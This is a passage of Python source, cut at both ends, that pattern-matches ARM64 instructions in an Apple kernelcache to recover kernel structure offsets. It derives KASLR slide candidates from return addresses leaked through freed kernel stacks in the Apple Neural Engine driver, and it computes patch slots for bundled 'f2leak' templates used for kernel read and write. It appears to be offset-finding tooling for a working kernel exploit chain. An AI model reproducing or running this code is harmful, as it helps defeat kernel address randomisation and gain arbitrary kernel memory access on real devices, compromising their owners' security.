    addr, cpu_datap = hits[0]
    out: dict[str, Any] = {
        "thread_machine_CpuDatap": {"value": cpu_datap, "evidence": hex(addr), "probe": "machine_load_context_cpudatap"},
    }
    insns = k.disasm(addr - 0x20, 0x220)
    # thread_id / cthread_self via msr
    for j, ins in enumerate(insns[:-1]):
        m = re.fullmatch(r"ldr (x\d+), \[x0, #0x([0-9a-f]+)\]", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        nxt = insns[j + 1]
        if nxt.mnemonic == "msr" and nxt.op_str.startswith("contextidr_el1"):
            out["thread_id"] = {"value": int(m.group(2), 16), "evidence": hex(ins.address), "probe": "machine_load_context_msr_contextidr"}
        if nxt.mnemonic == "msr" and nxt.op_str.startswith("tpidrro_el0"):
            out["thread_cthread_self"] = {"value": int(m.group(2), 16), "evidence": hex(ins.address), "probe": "machine_load_context_msr_tpidrro"}
    # kstackptr: add xD,x0,#imm; ldr xN,[xD]; ... autda xN,...
    for j, ins in enumerate(insns):
        m = re.fullmatch(r"add (x\d+), x0, #0x([0-9a-f]+)", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        rd = m.group(1)
        window = insns[j + 1:j + 6]
        if any(x.mnemonic == "ldr" and x.op_str.startswith("x") and f"[{rd}]" in x.op_str for x in window) and any(x.mnemonic == "autda" for x in window):
            out["thread_machine_kstackptr"] = {"value": int(m.group(2), 16), "evidence": hex(ins.address), "probe": "machine_load_context_kstackptr"}
            break
    # arm_kernel_saved_state_sp: ldr xN,[x1,#imm]; mov sp,xN
    for j, ins in enumerate(insns[:-1]):
        m = re.fullmatch(r"ldr (x\d+), \[x1, #0x([0-9a-f]+)\]", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        nxt = insns[j + 1]
        if nxt.mnemonic == "mov" and nxt.op_str == f"sp, {m.group(1)}":
            out["arm_kernel_saved_state_sp"] = {"value": int(m.group(2), 16), "evidence": hex(ins.address), "probe": "machine_load_context_saved_sp"}
            break
    # rop_pid / jop_pid: two consecutive key slots, each loaded as
    # ldr xN,[x0,#imm] immediately followed by ldr xM,[x3,#saved]. The
    # absolute saved-slot offsets differ by device (0x200/0x208 on older
    # layouts, 0x208/0x210 on newer A19 layouts), but both fields advance by 8.
    key_pairs = []
    for j in range(len(insns) - 1):
        m = re.fullmatch(r"ldr (x\d+), \[x0, #0x([0-9a-f]+)\]", f"{insns[j].mnemonic} {insns[j].op_str}")
        if not m:
            continue
        nxt = insns[j + 1]
        m2 = re.fullmatch(r"ldr (x\d+), \[x3, #0x([0-9a-f]+)\]", f"{nxt.mnemonic} {nxt.op_str}")
        if m2:
            key_pairs.append((int(m.group(2), 16), int(m2.group(2), 16), insns[j].address))
    for (imm1, saved1, addr1), (imm2, saved2, addr2) in zip(key_pairs, key_pairs[1:]):
        if imm2 == imm1 + 8 and saved2 == saved1 + 8:
            out["thread_machine_rop_pid"] = {"value": imm1, "evidence": hex(addr1), "probe": "machine_load_context_rop_pid"}
            out["thread_machine_jop_pid"] = {"value": imm2, "evidence": hex(addr2), "probe": "machine_load_context_jop_pid"}
            break
    if key_pairs and "thread_machine_rop_pid" not in out:
        # Older layouts (e.g. A13) have a single key block (apibkey/rop_pid);
        # the adjacent jop_pid field is at +8 in the same thread_machine struct.
        imm1, _, addr1 = key_pairs[0]
        out["thread_machine_rop_pid"] = {"value": imm1, "evidence": hex(addr1), "probe": "machine_load_context_rop_pid"}
        out["thread_machine_jop_pid"] = {"value": imm1 + 8, "evidence": hex(addr1), "probe": "machine_load_context_jop_pid_adjacent"}
    for name in ("thread_id", "thread_cthread_self", "thread_machine_kstackptr", "arm_kernel_saved_state_sp", "thread_machine_rop_pid", "thread_machine_jop_pid"):
        if name not in out:
            notes.append(f"{name} probe not found in machine_load_context window")
    return out, notes


def scan_task_exc_guard(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    w = k.words
    n = len(w)
    notes = []
    hits = []
    for i in range(n - 12):
        if not (is_ldrh(w[i]) and rn(w[i]) == 0 and is_adrp(w[i + 1])):
            continue
        adr_reg = reg(w[i + 1])
        if not (is_ldr32(w[i + 2]) and rn(w[i + 2]) == adr_reg):
            continue
        for j in range(i + 3, min(i + 10, n)):
            if is_str32(w[j]) and rn(w[j]) == 0:
                sec = imm12(w[i]) * 2
                guard = imm12(w[j]) * 4
                hits.append((k.code_base + i * 4, sec, guard, k.code_base + j * 4))
                break
    if len(hits) != 1:
        notes.append(f"task_exc_guard probe hits={len(hits)} (expected 1)")
        if not hits:
            return {}, notes
    addr, sec, guard, saddr = hits[0]
    return {
        "task_security_config": {"value": sec, "evidence": hex(addr), "probe": "task_exc_guard_setter_ldrh"},
        "task_exc_guard": {"value": guard, "evidence": hex(saddr), "probe": "task_exc_guard_setter_str"},
    }, notes


def scan_ipc(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    w = k.words
    n = len(w)
    notes = []
    hits = []
    for i in range(n - 5):
        if not (is_movz32(w[i]) and reg(w[i]) == 11 and ((w[i] >> 21) & 3) == 0):
            continue
        if not ((w[i + 1] & 0xFFE00000) == 0x9BA00000 and reg(w[i + 1]) == 11 and rn(w[i + 1]) == 10):
            continue
        if not (is_addi64(w[i + 2]) and reg(w[i + 2]) == 11 and rn(w[i + 2]) == 11):
            continue
        entry_size = (w[i] >> 5) & 0xFFFF
        if add_imm(w[i + 2]) != entry_size:
            continue
        hits.append((k.code_base + i * 4, entry_size))
    if len(hits) != 1:
        notes.append(f"ipc_entry_lookup probe hits={len(hits)} (expected 1)")
        if not hits:
            return {}, notes
    addr, entry_size = hits[0]
    insns = k.disasm(addr - 0x60, 0xC0)
    out: dict[str, Any] = {
        "sizeof_ipc_entry": {"value": entry_size, "evidence": hex(addr), "probe": "ipc_entry_lookup_stride"},
    }
    is_table = None
    for ins in insns:
        m = re.fullmatch(r"ldr (x\d+), \[x0, #0x([0-9a-f]+)\]!", f"{ins.mnemonic} {ins.op_str}")
        if m:
            is_table = int(m.group(2), 16)
            out["ipc_space_is_table"] = {"value": is_table, "evidence": hex(ins.address), "probe": "ipc_entry_lookup_smr_ptr"}
            break
    if is_table is None:
        notes.append("ipc_space.is_table probe not found near ipc_entry_lookup")
    # ie_bits is loaded at entry+8 right after the stride computation; ie_object is +0.
    # Newer kernels may use an instruction capstone cannot decode between the stride
    # add and the load, so identify the load by its following ie_bits mask.
    ie_bits = None
    for idx, ins in enumerate(insns):
        m = re.fullmatch(r"ldr (w\d+), \[x0, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        imm = int(m.group(2), 0)
        if not (0 < imm <= 0x40):
            continue
        r = m.group(1)
        win = insns[idx + 1:idx + 8]
        if any(x.mnemonic == "and" and re.fullmatch(rf"w\d+, {r}, #0x[0-9a-f]+", x.op_str) for x in win):
            ie_bits = imm
            out["ipc_entry_ie_bits"] = {"value": ie_bits, "evidence": hex(ins.address), "probe": "ipc_entry_lookup_ie_bits"}
            break
    if ie_bits == 8:
        out["ipc_entry_ie_object"] = {"value": 0, "evidence": hex(addr), "probe": "ipc_entry_layout:ie_bits@8_implies_object@0"}
    else:
        notes.append(f"ipc_entry ie_bits probe unexpected: {ie_bits}")
    return out, notes


def scan_vm_map_protect(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    start = syms.get("vm_map_protect")
    if start is None:
        notes.append("symbol vm_map_protect missing; vm_map probes skipped")
        return out, notes
    insns = k.disasm(start, 0x1100)
    def ins_text(x):
        return f"{x.mnemonic} {x.op_str}"
    # page_shift: ldrb w8,[x0,#imm] ... lsl w8,w9,w8 / mvn
    for idx, ins in enumerate(insns[:0x60 // 4 + 8]):
        m = re.fullmatch(r"ldrb (w\d+), \[x0, #0x([0-9a-f]+)\]", ins_text(ins))
        if not m:
            continue
        win = insns[idx + 1:idx + 5]
        if any(x.mnemonic == "lsl" and m.group(1) in x.op_str for x in win) and any(x.mnemonic == "mvn" for x in win):
            out["vm_map_page_shift"] = {"value": int(m.group(2), 16), "evidence": hex(ins.address), "probe": "vm_map_protect_page_shift"}
            break
    if "vm_map_page_shift" not in out:
        notes.append("vm_map_page_shift probe not found")
    # lock: mov xD,x0 ; add x0,x0,#imm ; bl
    lock_cands = []
    for idx in range(len(insns) - 2):
        a, b, c = insns[idx:idx + 3]
        if a.mnemonic == "mov" and a.op_str.endswith(", x0") and b.mnemonic == "add" and b.op_str.startswith("x0, x0, #") and c.mnemonic == "bl":
            imm = parse_hexish(b.op_str.split("#", 1)[1])
            if imm is not None and 0 < imm < 0x200:
                lock_cands.append((imm, b.address))
    if len(set(x[0] for x in lock_cands)) == 1:
        imm, addr = lock_cands[0]
        out["vm_map_lock"] = {"value": imm, "evidence": hex(addr), "probe": "vm_map_protect_lock_call"}
    else:
        notes.append(f"vm_map_lock candidates={[(hex(a), hex(b)) for a, b in lock_cands]}")
    # pmap: ldr xN,[xM,#imm]! ; movk xM,#...,lsl #48 ; ... autda
    pmap_cands = []
    for idx in range(len(insns) - 3):
        a = insns[idx]
        m = re.fullmatch(r"ldr (x\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]!", ins_text(a))
        if not m:
            continue
        reg_m = m.group(2)
        win = insns[idx + 1:idx + 10]
        has_movk = any(x.mnemonic == "movk" and x.op_str.startswith(f"{reg_m}, ") and "lsl #48" in x.op_str for x in win)
        has_aut = any(x.mnemonic in ("autda", "autia", "autib") for x in win)
        if has_movk and has_aut:
            pmap_cands.append((int(m.group(3), 0), a.address))
    if len(set(x[0] for x in pmap_cands)) == 1:
        imm, addr = pmap_cands[0]
        out["vm_map_pmap"] = {"value": imm, "evidence": hex(addr), "probe": "vm_map_protect_pmap_autda"}
    else:
        notes.append(f"vm_map_pmap candidates={[(hex(a), hex(b)) for a, b in pmap_cands]}")
    # entry start/end/wired: ldp xA,xB,[xE,#0x10] ... ldrh w,[xE,#imm]
    entry_cands = []
    for idx, ins in enumerate(insns):
        m = re.fullmatch(r"ldp (x\d+), (x\d+), \[(x\d+), #0x([0-9a-f]+)\]", ins_text(ins))
        if not m or int(m.group(4), 16) != 0x10:
            continue
        ereg = m.group(3)
        for x in insns[idx + 1:idx + 40]:
            m2 = re.fullmatch(rf"ldrh (w\d+), \[{ereg}, #0x([0-9a-f]+)\]", ins_text(x))
            if m2:
                entry_cands.append((ereg, int(m2.group(2), 16), ins.address))
                break
    if len(entry_cands) >= 1:
        # choose the first with wired offset != 0
        ereg, wired, addr = entry_cands[0]
        out["vm_map_entry_start"] = {"value": 0x10, "evidence": hex(addr), "probe": "vm_map_protect_entry_ldp"}
        out["vm_map_entry_end"] = {"value": 0x18, "evidence": hex(addr), "probe": "vm_map_protect_entry_ldp"}
        out["vm_map_entry_wired_count"] = {"value": wired, "evidence": hex(addr), "probe": "vm_map_protect_entry_ldrh"}
        # find flags: ldr wR,[ereg,#imm] ; ubfx w?,wR,#4,#3
        flags = None
        obj = None
        alias = None
        for idx, ins in enumerate(insns):
            m = re.fullmatch(rf"ldr (w\d+), \[{ereg}, #0x([0-9a-f]+)\]", ins_text(ins))
            if m:
                r = m.group(1)
                for x in insns[idx + 1:idx + 4]:
                    if x.mnemonic == "ubfx" and x.op_str.startswith(f"{x.op_str.split(',')[0]}") and f", {r}, #4, #3" in x.op_str:
                        flags = int(m.group(2), 16)
                        out["vm_map_entry_flags"] = {"value": flags, "evidence": hex(ins.address), "probe": "vm_map_protect_entry_flags_ubfx"}
                        break
            m = re.fullmatch(rf"ldr (x\d+), \[{ereg}, #0x([0-9a-f]+)\]", ins_text(ins))
            if m:
                r = m.group(1)
                for x in insns[idx + 1:idx + 4]:
                    if x.mnemonic == "and" and f", {r}, #3" in x.op_str:
                        obj = int(m.group(2), 16)
                        out["vm_map_entry_object_or_delta"] = {"value": obj, "evidence": hex(ins.address), "probe": "vm_map_protect_entry_obj_tag"}
                        break
        # submap/flag bitfield u32 at entry+0x24 (vm_map_protect loads it before the flags test)
        for ins in insns:
            m = re.fullmatch(rf"ldr w\d+, \[{ereg}, #(0x[0-9a-f]+|\d+)\]", ins_text(ins))
            if m and int(m.group(1), 0) in (0x20, 0x24):
                out["vm_map_entry_submap_flag"] = {"value": int(m.group(1), 0), "evidence": hex(ins.address), "probe": "vm_map_protect_entry_submap_flag"}
                break
        if flags is None:
            notes.append("vm_map_entry_flags probe not found")
        if obj is None:
            notes.append("vm_map_entry_object_or_delta probe not found")
        if flags is not None and obj is not None:
            alias_cands = []
            for ins in insns:
                m = re.fullmatch(rf"ldr (x\d+), \[{ereg}, #0x([0-9a-f]+)\]", ins_text(ins))
                if not m:
                    continue
                off = int(m.group(2), 16)
                if obj < off < flags:
                    alias_cands.append((off, ins.address))
            if len(set(x[0] for x in alias_cands)) == 1:
                off, addr = alias_cands[0]
                out["vm_map_entry_alias"] = {"value": off, "evidence": hex(addr), "probe": "vm_map_protect_entry_alias_load"}
            else:
                notes.append(f"vm_map_entry_alias candidates={[(hex(a), hex(b)) for a, b in alias_cands]}")
    else:
        notes.append("vm_map_entry start/end/wired probe not found")
    return out, notes


def scan_vm_object(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    dealloc = syms.get("vm_object_deallocate")
    if dealloc is not None:
        insns = k.disasm(dealloc, 0x200)
        for idx in range(len(insns) - 1):
            a = insns[idx]
            m = re.fullmatch(r"add (x\d+), (x\d+), #(0x[0-9a-f]+|\d+)", f"{a.mnemonic} {a.op_str}")
            if not m:
                continue
            hit = None
            for b in insns[idx + 1:idx + 4]:
                if b.mnemonic.startswith("ldadd") and f"[{m.group(1)}]" in b.op_str:
                    hit = b
                    break
            if hit is not None:
                out["vm_object_ref_count"] = {"value": int(m.group(3), 0), "evidence": hex(a.address), "probe": "vm_object_deallocate_ldadd_refcount"}
                break
        if "vm_object_ref_count" not in out:
            notes.append("vm_object_ref_count probe not found")
    else:
        notes.append("symbol vm_object_deallocate missing; ref_count skipped")
    comp = syms.get("vm_object_compressor_pager_create")
    if comp is not None:
        insns = k.disasm(comp, 0x120)
        for idx in range(len(insns) - 2):
            a, b, c = insns[idx:idx + 3]
            m = re.fullmatch(r"ldr (x\d+), \[(x\d+), #0x([0-9a-f]+)\]", f"{a.mnemonic} {a.op_str}")
            if not m:
                continue
            if b.mnemonic == "lsr" and b.op_str.startswith(f"{m.group(1)}, {m.group(1)}, #0x2e") and c.mnemonic == "cbnz":
                out["vm_object_vo_un1_vou_size"] = {"value": int(m.group(3), 16), "evidence": hex(a.address), "probe": "vm_object_compressor_pager_create_size"}
                break
        if "vm_object_vo_un1_vou_size" not in out:
            notes.append("vm_object_vo_un1_vou_size probe not found")
    else:
        notes.append("symbol vm_object_compressor_pager_create missing; vo_size skipped")
    return out, notes


SLIDE_PIN_SCHEMA = 1
SLIDE_PIN_KIND = "kaslr_leak_lr_vote"
# Full Terminus-compatible KASLR window: 0 .. 4 GiB - 16 KiB (NSLIDES = 1<<18).
# The old 0x10000000..0x70000000 range was empirical from 24A435 boots and can
# miss a valid wide-VA slide (issue #6); low_bits=36 keeps 32-bit carry.
SLIDE_PIN_MIN = 0x00000000
SLIDE_PIN_MAX = 0xFFFFC000
SLIDE_PIN_STEP = 0x4000
SLIDE_PIN_LOW_BITS = 36
SLIDE_PIN_LOW_MASK = (1 << SLIDE_PIN_LOW_BITS) - 1


def probe_slide_pin(k: Kernel) -> dict[str, Any] | None:
    """Derive KASLR slide-pin candidate LRs from the ANE kext sel0 call sites.

    The old 24A435 hardcoded leak LRs were saved return addresses on freed
    sel0-thread kernel stacks inside AppleH16ANEInterface.__TEXT_EXEC. Match
    their instruction signatures per build so the signed profile can carry the
    exact per-build candidate VAs (classic or wide VA) without device hardcodes.
    """
    def is_bl(w: int) -> bool:
        return (w & 0xFC000000) == 0x94000000

    def is_blr_key(w: int) -> bool:
        return (w & 0xFFFFFC00) in (0xD73F0800, 0xD73F0C00)

    patterns = [
        ("ane_sel0_lr0", lambda w, i: is_bl(w[i - 1]) and
         w[i:i + 4] == [0xf9404bf8, 0xf94057e0, 0x3dc02be0, 0x3d801fe0]),
        ("ane_sel0_lr1", lambda w, i: is_bl(w[i - 1]) and
         (w[i] & 0x9F00001F) == 0x90000001 and
         (w[i + 1] & 0xFFC00000) == 0xF9400000 and
         w[i + 2:i + 6] == [0xf84e8c30, 0xaa1303e0, 0xa9417bfd, 0xa8c24ff4]),
        ("ane_sel0_lr2", lambda w, i: is_blr_key(w[i - 1]) and
         w[i:i + 4] == [0x35000140, 0x52800000, 0x71000adf, 0x540000e3]),
        ("ane_sel0_lr3", lambda w, i: is_bl(w[i - 1]) and
         w[i:i + 4] == [0x340000c0, 0x910803ff, 0xa9427bfd, 0xa9414ff4]),
    ]
    best: dict[str, Any] | None = None
    for name in sorted(k.images):
        if not re.fullmatch(r"com\.apple\.driver\.AppleH\d+ANEInterface", name):
            continue
        img = k.images[name]
        te = next((s for s in img.segments if s.name == "__TEXT_EXEC" and s.filesize >= 4), None)
        if te is None:
            continue
        code = k.blob[te.fileoff:te.fileoff + te.filesize]
        w = [struct.unpack_from("<I", code, off)[0] for off in range(0, len(code) - 3, 4)]
        cands: list[dict[str, Any]] = []
        for pname, pred in patterns:
            hits = [te.vmaddr + i * 4 for i in range(1, len(w) - 5) if pred(w, i)]
            for idx, va in enumerate(hits):
                cname = pname if len(hits) == 1 else f"{pname}_{idx}"
                cands.append({
                    "name": cname,
                    "va": va,
                    "low36": va & SLIDE_PIN_LOW_MASK,
                    "offset": va - te.vmaddr,
                    "pattern": pname,
                })
        if cands and (best is None or len(cands) > len(best["candidates"])):
            best = {
                "schema": SLIDE_PIN_SCHEMA,
                "kind": SLIDE_PIN_KIND,
                "source": {
                    "bundle_id": name,
                    "segment": "__TEXT_EXEC",
                    "vmaddr": te.vmaddr,
                    "vmsize": te.vmsize,
                },
                "slide": {
                    "min": SLIDE_PIN_MIN,
                    "max": SLIDE_PIN_MAX,
                    "step": SLIDE_PIN_STEP,
                    "low_bits": SLIDE_PIN_LOW_BITS,
                    "low_mask": SLIDE_PIN_LOW_MASK,
                },
                "vote": {
                    "min_hits": 12,
                    "min_distinct": min(4, len(cands)),
                    "min_ratio": 2,
                    "require_all": True,
                },
                "candidates": cands,
            }
    return best


ANE_TEMPLATE_SCHEMA = 1
ANE_TEMPLATE_KIND = "ane_f2_slot_map"

# Fixed file offsets inside lara's bundled templates (f2leak_tpl.hwx / leak23.hwx).
ANE_TEMPLATE_PATCH_OFFSETS = {
    "read": {
        "p_x21_lo": 0x4184,
        "p_x21_hi": 0x42B8,
        "p_x20_add": 0x43EC,
        "p_x28_add": 0x4520,
        "v64_lo": 0x41BC,
        "v64_hi": 0x42F0,
        "delta20": 0x4440,
        "delta28": 0x4574,
    },
    "write": {
        "p_x20_lo": 0x4184,
        "p_x20_hi": 0x42B8,
        "p_x21_lo": 0x43EC,
        "p_x21_hi": 0x4520,
        "p_x28_add": 0x4654,
        "p_x20_add": 0x4788,
        "x20_lo_value": 0x41BC,
        "x20_lo_zero": 0x41D8,
        "x20_hi_value": 0x42F0,
        "x20_hi_zero": 0x430C,
        "x21_lo_value": 0x4424,
        "x21_lo_zero": 0x4440,
        "x21_hi_value": 0x4558,
        "x21_hi_zero": 0x4574,
        "x28_add_zero": 0x468C,
        "x28_add_value": 0x46A8,
        "x20_add_zero": 0x47C0,
        "x20_add_zero2": 0x47DC,
    },
}


def _ane_parse_prologue(insns: list[Any]) -> tuple[int, dict[str, int]]:
    frame = 0
    saved: dict[str, int] = {}
    seen_frame = False
    for ins in insns[:20]:
        t = f"{ins.mnemonic} {ins.op_str}"
        m = re.fullmatch(r"stp (x\d+), (x\d+), \[sp, #(-?0x[0-9a-f]+|-?\d+)\](!?)", t)
        if m:
            r1, r2, imm, pre = m.group(1), m.group(2), int(m.group(3), 0), m.group(4)
            if pre == "!":
                frame += -imm
            else:
                saved[r1] = imm
                saved[r2] = imm + 8
            continue
        m = re.fullmatch(r"sub sp, sp, #(0x[0-9a-f]+|\d+)", t)
        if m:
            frame += int(m.group(1), 0)
            seen_frame = True
            continue
        if ins.mnemonic in ("bti", "pacibsp") or t.startswith("add x29, sp"):
            continue
        if seen_frame:
            break
    return frame, saved


def _ane_disasm(k: Kernel, te: Segment, va: int, n: int) -> list[Any]:
    """Disassemble up to n bytes, skipping words capstone cannot decode.

    Some 27.x ANE images use a pacibsp encoding capstone's decoder rejects;
    skipping the 4-byte word keeps the rest of the prologue/body readable.
    """
    if not (te.vmaddr <= va < te.vmaddr + te.vmsize):
        return []
    out: list[Any] = []
    end = min(va + n, te.vmaddr + te.vmsize)
    cur = va
    while cur < end:
        off = te.fileoff + (cur - te.vmaddr)
        ins = list(k.md.disasm(k.blob[off:off + 4], cur))
        if ins:
            out.append(ins[0])
        cur += 4
    return out


def probe_ane_template(k: Kernel, offsets: dict[str, int]) -> dict[str, Any] | None:
    """Derive per-build ANE F2 template slot/delta parameters from the ANE kext.

    Finds the ANE_DoProgramCreate success-path store pair
    `str xV,[xB1]; str xV,[xB2,#store_offset]`, reconstructs the caller
    frame chain (populateAllIOBinds -> populateBufferBinds -> programLoad ->
    ANE_CompleteProgramCreate) to compute the F2-B stack-slot indices for the
    saved base/value registers and the A-add slots, and reads the sel0
    read-path resource/pointer offsets to compute the kread delta28.
    """
    helper = offsets.get("ane_helper")
    consumer = offsets.get("ane_consumer")
    allbinds = offsets.get("ane_immediate_caller")
    if not (isinstance(helper, int) and isinstance(consumer, int) and isinstance(allbinds, int)):
        return None

    def dis(te: Segment, va: int, n: int) -> list[Any]:
        return _ane_disasm(k, te, va, n)

    def find_func_start(te: Segment, words: list[int], addr: int) -> int | None:
        i = (addr - te.vmaddr) // 4
        for j in range(i - 1, max(0, i - 0x3000 // 4), -1):
            w = words[j]
            # 27.0 beta 1 ANE functions start directly with pacibsp (no bti c);
            # older builds have `bti c; pacibsp` - keep returning the bti c.
            if w in (0xD503237F, 0xDAC1A7FE):
                if j > 0 and words[j - 1] == 0xD503245F:
                    return te.vmaddr + (j - 1) * 4
                return te.vmaddr + j * 4
            if w != 0xD503245F or j + 1 >= len(words):
                continue
            nxt = words[j + 1]
            if nxt in (0xD503237F, 0xDAC1A7FE):
                return te.vmaddr + j * 4
            if j + 2 < len(words) and (words[j + 2] & 0xFFC003FF) == 0xD10003FF:
                return te.vmaddr + j * 4
        return None

    def bl_targets(te: Segment, words: list[int], fs: int, end: int) -> dict[int, int]:
        out: dict[int, int] = {}
        a = max(0, (fs - te.vmaddr) // 4)
        b = min(len(words), (end - te.vmaddr) // 4)
        for i in range(a, b):
            x = words[i]
            if (x & 0xFC000000) == 0x94000000:
                imm = x & 0x03FFFFFF
                if imm & (1 << 25):
                    imm -= 1 << 26
                tgt = te.vmaddr + i * 4 + (imm << 2)
                out[tgt] = out.get(tgt, 0) + 1
        return out

    def callers_of(te: Segment, words: list[int], target: int) -> list[int]:
        out = []
        for i, x in enumerate(words):
            if (x & 0xFC000000) == 0x94000000:
                imm = x & 0x03FFFFFF
                if imm & (1 << 25):
                    imm -= 1 << 26
                if te.vmaddr + i * 4 + (imm << 2) == target:
                    out.append(te.vmaddr + i * 4)
        return out

    for name in sorted(k.images):
        if not re.fullmatch(r"com\.apple\.driver\.AppleH\d+ANEInterface", name):
            continue
        ane = k.images[name]
        te = next((s for s in ane.segments if s.name == "__TEXT_EXEC" and s.filesize >= 4), None)
        if te is None:
            continue
        code = k.blob[te.fileoff:te.fileoff + te.filesize]
        words = [struct.unpack_from("<I", code, i)[0] for i in range(0, len(code) - 3, 4)]

        # Candidate store pairs: str xV,[xB1] ; str xV,[xB2,#imm]
        # (24A435/24B156 use x20/x28; 24C69 uses x20/x26.)
        candidates: list[tuple[int, int, int, int, int]] = []
        for i in range(len(words) - 1):
            a, b = words[i], words[i + 1]
            if (a & 0xFFC00000) != 0xF9000000 or (b & 0xFFC00000) != 0xF9000000:
                continue
            rt_a, rt_b = a & 0x1F, b & 0x1F
            rn_a, rn_b = (a >> 5) & 0x1F, (b >> 5) & 0x1F
            imm_a, imm_b = ((a >> 10) & 0xFFF) * 8, ((b >> 10) & 0xFFF) * 8
            if rt_a != rt_b or not (19 <= rt_a <= 28):
                continue
            if imm_a != 0 or not (0x800 <= imm_b <= 0x4000):
                continue
            if rn_a == 31 or rn_b == 31 or rn_a == rn_b:
                continue
            candidates.append((te.vmaddr + i * 4, imm_b, rt_a, rn_a, rn_b))
        if not candidates:
            continue

        # Read-path (sel0) offsets: function ends add x0,x8,x9; ret.
        read_ins = None
        for i in range(len(words) - 1):
            if words[i] == 0x8B090100 and words[i + 1] == 0xD65F03C0:
                read_ins = dis(te, te.vmaddr + i * 4 - 0x70, 0x80)
                break
        res_off = ptr_off = final_off = None
        if read_ins:
            for idx, ins in enumerate(read_ins):
                m = re.fullmatch(r"ldr x9, \[x8, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
                if m and idx + 2 < len(read_ins):
                    m2 = re.fullmatch(r"ldr x9, \[x9, #(0x[0-9a-f]+|\d+)\]",
                                      f"{read_ins[idx + 2].mnemonic} {read_ins[idx + 2].op_str}")
                    if m2:
                        res_off = int(m.group(1), 0)
                        ptr_off = int(m2.group(1), 0)
                        break
            for ins in read_ins:
                m = re.fullmatch(r"ldr x8, \[x8, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
                if m:
                    final_off = int(m.group(1), 0)
        # Beta-1 style read helper has no `add x0,x8,x9; ret`; its final load is
        # ldr x8,[x8,#store_offset+8] preceded by ldr x9,[x8,#res]; cbz; ldr x9,[x9,#0x70].
        # The fallback is resolved per candidate store offset below.

        # Bind-descriptor stack bases: helper receives x2 = allbinds.sp + off.
        x2_offs = []
        for site in callers_of(te, words, helper):
            for ins in dis(te, site - 0x30, 0x30):
                if ins.address < site and ins.mnemonic == "add" and ins.op_str.startswith("x2, sp, #"):
                    x2_offs.append(int(ins.op_str.split("#", 1)[1], 0))
        if not x2_offs:
            continue
        x2_off = x2_offs[0]
        a_e = b_e = None
        h_ins = dis(te, helper, 0x100)
        for idx, ins in enumerate(h_ins):
            m = re.fullmatch(r"str xzr, \[x12, #(0x[0-9a-f]+|\d+)\]!", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            a_e = int(m.group(1), 0)
            for ins2 in h_ins[idx + 1:idx + 8]:
                m2 = re.fullmatch(r"str xzr, \[x13, #(0x[0-9a-f]+|\d+)\]!", f"{ins2.mnemonic} {ins2.op_str}")
                if m2:
                    b_e = a_e + int(m2.group(1), 0)
                    break
            if b_e is not None:
                break
        if a_e is None or b_e is None:
            continue
        b_base = x2_off + b_e
        a_base = x2_off + a_e
        all_fr, _ = _ane_parse_prologue(dis(te, allbinds, 0x40))
        buf_fr, _ = _ane_parse_prologue(dis(te, consumer, 0x40))
        s_load = all_fr + buf_fr

        # Candidate ancestors that call the buffer-bind consumer.
        load_cands = []
        for site in callers_of(te, words, consumer):
            fs = find_func_start(te, words, site)
            if fs is None:
                continue
            fr, saved = _ane_parse_prologue(dis(te, fs, 0x40))
            if saved:
                load_cands.append((fs, fr, saved))
        if not load_cands:
            continue

        for store_pc, store_offset, vreg, b1reg, b2reg in candidates:
            res_c, ptr_c, final_c = res_off, ptr_off, final_off
            if res_c is None or ptr_c is None:
                want_final = store_offset + 8
                for wi, w in enumerate(words):
                    if (w & 0xFFC003FF) != 0xF9400108 or ((w >> 10) & 0xFFF) * 8 != want_final:
                        continue
                    win = dis(te, te.vmaddr + wi * 4 - 0x40, 0x50)
                    found = None
                    for idx, ins in enumerate(win):
                        m = re.fullmatch(r"ldr x9, \[x8, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
                        if not m or idx + 2 >= len(win):
                            continue
                        m2 = re.fullmatch(r"ldr x9, \[x9, #(0x[0-9a-f]+|\d+)\]",
                                          f"{win[idx + 2].mnemonic} {win[idx + 2].op_str}")
                        if m2:
                            found = (int(m.group(1), 0), int(m2.group(1), 0), want_final)
                    if found:
                        res_c, ptr_c, final_c = found
                        break
            if res_c is None or ptr_c is None:
                continue
            do_fs = find_func_start(te, words, store_pc)
            if do_fs is None:
                continue
            comp = None
            for tgt, count in bl_targets(te, words, do_fs, store_pc + 0x20).items():
                if count < 2 or not (te.vmaddr <= tgt < te.vmaddr + te.vmsize):
                    continue
                fr, saved = _ane_parse_prologue(dis(te, tgt, 0x40))
                if f"x{vreg}" in saved and f"x{b1reg}" in saved and fr == 0xE0:
                    comp = (tgt, fr, saved)
                    break
            if comp is None:
                continue
            load = next(((fs, fr, saved) for fs, fr, saved in load_cands if f"x{b2reg}" in saved), None)
            if load is None:
                continue
            load_fs, load_fr, load_saved = load
            s_comp = s_load + load_fr
            rel_v = s_comp + comp[2][f"x{vreg}"]
            rel_b1 = s_comp + comp[2][f"x{b1reg}"]
            rel_b2 = s_load + load_saved[f"x{b2reg}"]
            if any((v - b_base) % 4 for v in (rel_v, rel_b1, rel_b2)):
                continue
            slots = {
                "x20_lo": (rel_b1 - b_base) // 4,
                "x20_hi": (rel_b1 - b_base) // 4 + 1,
                "x21_lo": (rel_v - b_base) // 4,
                "x21_hi": (rel_v - b_base) // 4 + 1,
                "x28_lo": (rel_b2 - b_base) // 4,
                "x28_hi": (rel_b2 - b_base) // 4 + 1,
                "x20_add": (rel_b1 - a_base) // 4,
                "x28_add": (rel_b2 - a_base) // 4,
            }
            delta28 = (res_c - store_offset) & 0xFFFFFFFF
            return {
                "schema": ANE_TEMPLATE_SCHEMA,
                "kind": ANE_TEMPLATE_KIND,
                "source": {
                    "bundle_id": name,
